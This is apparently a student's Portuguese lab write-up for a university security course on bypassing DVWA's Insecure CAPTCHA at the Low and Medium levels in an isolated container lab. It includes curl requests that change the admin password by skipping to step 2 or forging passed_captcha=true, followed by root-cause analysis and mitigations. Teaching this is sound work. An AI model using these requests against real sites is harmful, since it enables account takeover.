<a name="insecure-captcha-dvwa"></a>
# Exploração de Insecure CAPTCHA (DVWA) — Níveis Low e Medium

**Disciplina:** Segurança da Informação — UFRN/IMD
**Professor:** Ramon Fontes
**Aluno:** Nathan Martes Passos de Oliveira
**Atividade:** Exploitation and Post-Exploitation (Capítulo 6) — DVWA
**Imagem do alvo:** `ramonfontes/xss_attack` (DVWA)

---

## Summary

Este documento descreve, de forma reproduzível, a exploração da vulnerabilidade
**Insecure CAPTCHA** do DVWA (Damn Vulnerable Web Application), nos níveis de
segurança **Low** e **Medium**. O cenário usa o Containernet com um servidor web
vulnerável (Alice) e uma estação de ataque (Chuck), seguindo o padrão do Capítulo 6.

O diferencial desta abordagem é que os artefatos da aplicação (parâmetros `step` e
`passed_captcha`) são **descobertos via DevTools do navegador** (inspeção do tráfego
HTTP real), e não pelo botão *View Source* do DVWA — reproduzindo a metodologia
black-box de um teste de intrusão real. A exploração é realizada com `curl`.

## Disclaimer

Esta atividade deve ser realizada exclusivamente dentro da topologia virtual
isolada (Containernet), contra a imagem Docker intencionalmente vulnerável
fornecida para fins didáticos. As técnicas aqui descritas não devem ser usadas
contra sistemas de terceiros sem autorização explícita — isso poderá configurar
crime de acordo com a legislação vigente (Lei 12.737/2012).

## Table of Contents

---

- [1. A vulnerabilidade Insecure CAPTCHA](#conceito)
- [2. Script de topologia](#topologia)
- [3. Execução do ambiente](#execucao)
- [4. Acesso inicial ao DVWA](#acesso)
- [5. Descoberta dos artefatos via DevTools](#descoberta)
- [6. Exploração — Nível Low](#low)
- [7. Exploração — Nível Medium](#medium)
- [8. Comparação entre os níveis](#comparacao)
- [9. Causa raiz e mitigação](#causa-raiz)

---

<a name="conceito"></a>
## 1. A vulnerabilidade Insecure CAPTCHA

O módulo protege uma **troca de senha** com CAPTCHA (reCAPTCHA do Google),
implementada em **duas etapas**:

1. **Step 1:** o usuário informa a nova senha e resolve o CAPTCHA → o servidor valida.
2. **Step 2:** o servidor grava a nova senha no banco de dados.

A falha não está no CAPTCHA, e sim em **como o servidor confia que ele foi
resolvido**. A ação crítica (gravar a senha) não é protegida por uma validação
server-side confiável, permitindo que um atacante pule ou falsifique a verificação.

<a name="topologia"></a>
## 2. Script de topologia

Mesmo padrão do Capítulo 6: um switch ligando o servidor web vulnerável (Alice, com
a imagem DVWA) ao atacante (Chuck). O nome `mysite.com` é resolvido localmente para
o IP do servidor.

```python
#!/usr/bin/python
import os

from containernet.net import Containernet
from containernet.cli import CLI
from containernet.term import makeTerm
from mininet.log import info, setLogLevel


def topology():
    """Create a network."""
    DISPLAY_ID = 0
    net = Containernet(ipBase='10.200.0.0/24')

    os.system('sudo xhost +local:docker')
    os.system('export DISPLAY=:{}'.format(DISPLAY_ID))

    info("*** Creating nodes\n")
    s1 = net.addSwitch('s1', failMode="standalone")
    webserver1 = net.addDocker('webserver', dimage="ramonfontes/xss_attack", cpu_shares=20,
                               volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                               environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
                               mac='00:00:00:00:00:01')
    chuck1 = net.addDocker('chuck', dimage="ramonfontes/seguranca", cpu_shares=20,
                           volumes=['/tmp/.X11-unix:/tmp/.X11-unix:rw'],
                           environment={'DISPLAY': ":{}".format(DISPLAY_ID)},
                           mac='00:00:00:00:00:02')

    info("*** Creating Links\n")
    net.addLink(s1, webserver1)
    net.addLink(s1, chuck1)

    info("*** Starting network\n")
    net.build()
    s1.start([])

    webserver1.cmd("echo '10.200.0.1 webserver' > /etc/hosts")
    chuck1.cmd("echo '10.200.0.1 mysite.com' > /etc/hosts")
    makeTerm(webserver1, cmd="bash -c './main.sh'")

    info("*** Running CLI\n")
    CLI(net)

    info("*** Stopping network\n")
    net.stop()


if __name__ == '__main__':
    setLogLevel('info')
    topology()
```

<a name="execucao"></a>
## 3. Execução do ambiente

```bash
docker pull ramonfontes/xss_attack
docker pull ramonfontes/seguranca
sudo mn -c
sudo python3 lab-captcha.py
```

<a name="acesso"></a>
## 4. Acesso inicial ao DVWA

No terminal de Chuck, abra o navegador:

```bash
chuck# firefox http://mysite.com/vulnerabilities/captcha/ &
```

- Faça login com as credenciais padrão: **admin / password**
- Clique em **Create / Reset Database** (se solicitado) e faça login novamente
- Em **DVWA Security**, confirme o nível desejado (começaremos em *Low*)

<a name="descoberta"></a>
## 5. Descoberta dos artefatos via DevTools

Em vez de usar o botão *View Source* (muleta didática do DVWA), descobrimos os
parâmetros observando o tráfego HTTP real — metodologia black-box.

1. Na página `http://mysite.com/vulnerabilities/captcha/`, pressione **F12** para
   abrir o DevTools e vá à aba **Network (Rede)**.
2. Preencha uma nova senha qualquer e envie o formulário.
3. Clique na requisição **POST** capturada e abra a aba **Request / Payload**.

**Artefatos observados (step 1):**

```
step                  = 1
password_new          = <senha digitada>
password_conf         = <senha digitada>
g-recaptcha-response  = <token do CAPTCHA>
user_token            = <token anti-CSRF>
Change                = Change
```

4. Ao avançar para a segunda etapa, inspecione o HTML retornado (aba **Response**)
   ou o DOM ao vivo (aba **Inspector**). No nível *Medium*, aparece o campo oculto:

```html
<input type="hidden" name="passed_captcha" value="true">
```

Dessa forma, descobrimos `step` e `passed_captcha` **sem ler o código-fonte do
servidor**, apenas observando o que a aplicação envia e recebe.

> O `user_token` é um token anti-CSRF renovado a cada carregamento da página.
> Capture o valor atual na aba Network (ou no HTML da página) imediatamente antes
> de montar a requisição com `curl`.

### Obtenção do cookie de sessão

Para o `curl` agir como o usuário autenticado, copie o cookie de sessão:
DevTools → aba **Storage / Application → Cookies**:

```
PHPSESSID = <id_da_sessao>
security  = low        (ou medium)
```

<a name="low"></a>
## 6. Exploração — Nível Low

**Lógica vulnerável:** o CAPTCHA é validado apenas no `step=1`. O `step=2` grava a
senha **sem revalidar o CAPTCHA**. Basta enviar a requisição direto com `step=2`.

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=low" \
  --data "step=2&password_new=hacked&password_conf=hacked&user_token=<token>&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado:**

```
Password Changed.
```

A senha do admin foi alterada para `hacked` sem que nenhum CAPTCHA fosse resolvido.

<a name="medium"></a>
## 7. Exploração — Nível Medium

Mude o nível para **Medium** em *DVWA Security* e capture o novo `user_token`.

**Lógica vulnerável:** o `step=2` passa a checar um campo oculto `passed_captcha`,
mas esse valor vem **do próprio cliente**. Basta incluí-lo como `true`.

```bash
chuck# curl -s -b "PHPSESSID=<id>; security=medium" \
  --data "step=2&password_new=hacked&password_conf=hacked&passed_captcha=true&user_token=<token>&Change=Change" \
  http://mysite.com/vulnerabilities/captcha/ | grep -i "Password"
```

**Resultado esperado:**

```
Password Changed.
```

A única diferença em relação ao Low foi adicionar `passed_captcha=true` — um valor
que o servidor deveria controlar, mas que o cliente fornece livremente.

<a name="comparacao"></a>
## 8. Comparação entre os níveis

| Nível | Controle de segurança | Como burlar | Causa raiz |
|---|---|---|---|
| **Low** | CAPTCHA validado só no step 1 | Enviar `step=2` direto | Verificação ausente na ação crítica |
| **Medium** | Campo oculto `passed_captcha` | Adicionar `passed_captcha=true` | Confiança em dado controlado pelo cliente |
| **High / Impossible** | Revalida o CAPTCHA no servidor + exige senha atual | Não burlável por este método | Validação server-side correta |

<a name="causa-raiz"></a>
## 9. Causa raiz e mitigação

### Causa raiz

Em ambos os níveis, a ação sensível (gravar a nova senha) é executada **sem uma
validação server-side confiável** de que o CAPTCHA foi realmente resolvido. No Low,
a verificação simplesmente não existe no passo crítico; no Medium, ela depende de um
campo (`passed_captcha`) que trafega pelo cliente e, portanto, é manipulável.

### Mitigações (o que o nível *Impossible* implementa)

- Validar o CAPTCHA **no servidor, no momento da ação crítica** — nunca confiar em
  flags enviadas pelo cliente.
- Armazenar o estado "CAPTCHA resolvido" **na sessão do servidor**, não em um campo
  de formulário.
- Exigir a **senha atual** para efetuar a troca (defesa em profundidade).
- Tratar as duas etapas como uma transação validada inteiramente no backend.

## Referências

- DVWA — Damn Vulnerable Web Application: https://github.com/digininja/DVWA
- OWASP — Insufficient Anti-automation / Broken Authentication
- Capítulo 6 — *Exploitation and Post-Exploitation* (material da disciplina)
- Imagens Docker: `ramonfontes/xss_attack`, `ramonfontes/seguranca`
